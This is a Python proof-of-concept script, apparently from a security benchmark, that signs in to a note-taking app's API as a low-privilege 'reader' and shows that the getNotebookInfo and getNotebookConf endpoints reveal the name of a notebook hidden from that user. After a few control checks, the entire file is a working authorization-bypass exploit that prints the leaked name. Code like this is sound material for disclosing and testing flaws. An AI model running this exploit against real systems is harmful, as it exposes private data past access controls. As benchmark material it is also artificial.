#!/usr/bin/env python3
"""Hidden-notebook name leak to publish readers via getNotebookInfo / getNotebookConf.
usage: python3 -I proof.py http://127.0.0.1:6808 [hidden-notebook-id]
The reader cannot create notebooks (and has no admin access), so the data comes from the bench's
first-run setup (setup_site.py): reader account + a notebook set to publish-invisible whose id is in
/tmp/hidden-notebook-id.txt."""
import base64, json, sys, urllib.request, urllib.error

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:6808'
USER, PW = 'reader', 'Local-test-only-0001!'
try:
    HID = sys.argv[2] if len(sys.argv) > 2 else open('/tmp/hidden-notebook-id.txt').read().strip()
except OSError:
    print('no hidden notebook id available'); print('PROOF: FAILED'); sys.exit(1)
AUTH = 'Basic ' + base64.b64encode(f'{USER}:{PW}'.encode()).decode()

def post(path, body):
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(),
                                 headers={'Content-Type': 'application/json', 'Authorization': AUTH})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, json.loads(r.read() or b'null')
    except urllib.error.HTTPError as e:
        return e.code, None

def fail(msg):
    print('FAIL:', msg); print('PROOF: FAILED'); sys.exit(1)

# --- controls: the publish-visibility rule holds on the guarded paths ---
st, ls = post('/api/notebook/lsNotebooks', {})
if st != 200 or not ls or ls.get('code') != 0:
    fail(f'reader cannot sign in / lsNotebooks failed ({st})')
visible = {n['id']: n['name'] for n in ls['data']['notebooks']}
print('control lsNotebooks (reader) sees:', visible)
if HID in visible:
    fail('hidden notebook is listed to the reader; setup is not as expected')
st, _ = post('/api/notebook/getEncryptedNotebookStatus', {})
print('control getEncryptedNotebookStatus (fixed endpoint) ->', st)
if st != 403:
    fail('fixed endpoint is not admin-only here')
st, ld = post('/api/filetree/listDocsByPath', {'notebook': HID, 'path': '/'})
print('control listDocsByPath(hidden) ->', st, ld and ld.get('data', {}).get('files'))

# --- gap: notebook-id-taking metadata endpoints skip the publish-access check ---
leaks = {}
st, info = post('/api/notebook/getNotebookInfo', {'notebook': HID})
if st == 200 and info and info.get('code') == 0:
    bi = info['data']['boxInfo']
    print('getNotebookInfo(hidden) ->', json.dumps(bi))
    leaks['getNotebookInfo'] = bi.get('name')
st, conf = post('/api/notebook/getNotebookConf', {'notebook': HID})
if st == 200 and conf and conf.get('code') == 0:
    print('getNotebookConf(hidden) ->', json.dumps(conf['data']))
    leaks['getNotebookConf'] = conf['data'].get('name')

leaked = {k: v for k, v in leaks.items() if v and v not in visible.values()}
if not leaked:
    fail('hidden notebook name was not disclosed')
for k, v in leaked.items():
    print(f'LEAK via /api/notebook/{k}: hidden notebook name = {v!r}')
print('PROOF: OK')
sys.exit(0)
